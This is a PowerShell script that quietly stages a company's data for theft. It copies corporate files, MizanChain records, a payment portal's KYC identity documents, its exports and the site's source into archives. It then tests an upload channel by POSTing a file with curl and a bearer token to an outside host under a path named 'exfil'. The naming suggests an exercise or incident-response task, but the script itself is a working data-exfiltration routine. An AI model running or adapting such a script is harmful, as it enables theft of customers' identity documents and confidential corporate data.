$ErrorActionPreference='SilentlyContinue'
$Stage='C:\Temp\artex_stage'; Remove-Item $Stage -Recurse -Force -ErrorAction SilentlyContinue; New-Item -ItemType Directory $Stage | Out-Null
Copy-Item C:\CorpData\* $Stage\CorpData -Recurse -Force
Copy-Item C:\ProgramData\MizanChain\records\* $Stage\Records -Recurse -Force
Add-Type -AssemblyName System.IO.Compression.FileSystem
Compress-Archive -Path 'C:\inetpub\mizanpay\App_Data\kyc' -DestinationPath "$Stage\kyc.zip" -Force
$ex='C:\inetpub\mizanpay\App_Data\exports'; if(Test-Path $ex){ Compress-Archive -Path $ex -DestinationPath "$Stage\exports.zip" -Force }
$tmp='C:\Temp\sitecopy'; Remove-Item $tmp -Recurse -Force -ErrorAction SilentlyContinue
robocopy 'C:\inetpub\mizanpay' $tmp /E /XD 'C:\inetpub\mizanpay\App_Data\kyc' 'C:\inetpub\mizanpay\uploads' /NFL /NDL /NJH /NJS | Out-Null
Compress-Archive -Path "$tmp\*" -DestinationPath "$Stage\portal_site.zip" -Force
"STAGED"; Get-ChildItem $Stage -Recurse -File | ForEach-Object { "{0}`t{1}" -f $_.FullName,$_.Length }
"### probe"; 'artex-probe-from-web01' | Set-Content "$Stage\probe.txt"
$c = & curl.exe -s -m 30 -o "$Stage\probe.out" -w "%{http_code}" -X POST "https://artex.agenticir.si/api/workspace/upload?path=tasks/13/i172/exfil" -H "Authorization: Bearer <ARTEX workspace API JWT>" -F "file=@$Stage\probe.txt"
"curl=$c"; Get-Content "$Stage\probe.out" -Raw